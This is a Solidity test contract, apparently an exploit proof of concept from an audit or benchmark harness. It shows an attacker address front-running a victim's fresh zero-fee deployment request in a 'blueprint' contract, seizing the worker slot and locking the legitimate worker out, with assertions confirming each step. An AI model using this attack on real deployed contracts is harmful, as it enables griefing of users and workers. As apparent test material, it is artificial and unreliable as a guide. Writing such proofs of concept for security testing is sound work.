// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L10_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Request A: legitimate worker claims it successfully (probe before).
        bytes32 pidA = bytes32(uint256(1001));
        vm.prank(VICTIM);
        bytes32 reqA = blueprint.createProjectIDAndDeploymentRequest(
            pidA, "base64ProposalA", "https://server.example"
        );

        bytes memory dataA = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pidA, reqA
        );
        vm.prank(WORKER);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataA);
        assertTrue(okBefore, "legit worker could not claim fresh request before attack");

        // Request B: victim creates a fresh zero-fee request with dummy worker.
        bytes32 pidB = bytes32(uint256(1002));
        vm.prank(VICTIM);
        bytes32 reqB = blueprint.createProjectIDAndDeploymentRequest(
            pidB, "base64ProposalB", "https://server.example"
        );

        // Attacker front-runs and claims the fresh request.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        (BlueprintCore.Status status, address assignedWorker) =
            blueprint.requestDeploymentStatus(reqB);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "attacker did not claim request");
        assertEq(assignedWorker, ATTACKER, "attacker not assigned as worker");

        // Legit worker can no longer claim the fresh request (probe after).
        bytes memory dataB = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pidB, reqB
        );
        vm.prank(WORKER);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataB);
        assertFalse(okAfter, "legit worker still able to claim after attacker griefing");
    }
}
